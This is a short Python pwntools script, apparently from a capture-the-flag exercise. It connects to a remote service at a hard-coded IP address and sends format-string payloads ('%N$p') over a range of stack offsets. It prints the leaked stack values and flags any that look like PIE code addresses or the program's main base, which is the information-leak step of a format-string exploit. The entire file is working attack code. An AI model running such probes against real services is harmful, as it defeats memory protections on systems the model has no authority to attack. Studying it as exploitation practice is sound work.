from pwn import *
context.log_level='error'
HOST,PORT='56.10.9.206',1338
def leak(n):
    p=remote(HOST,PORT)
    p.recvuntil(b']> ')
    p.sendline(b'tip %%%d$p'%n)
    p.recvuntil(b'[PRINTED]: ')
    v=p.recvuntil(b'\n',drop=True).strip()
    p.close()
    try: return int(v,16)
    except: return None
for n in range(108,150):
    x=leak(n)
    if x is None:
        continue
    tag=''
    if (x>>40)==0x55 or 0x550000000000<=x<0x600000000000:
        tag='<CODE/PIE>'
    if x and (x&0xfff)==0x1c0:
        tag+=' <=MAIN base+0x11c0>'
    print('arg %d => %#x %s'%(n,x,tag))
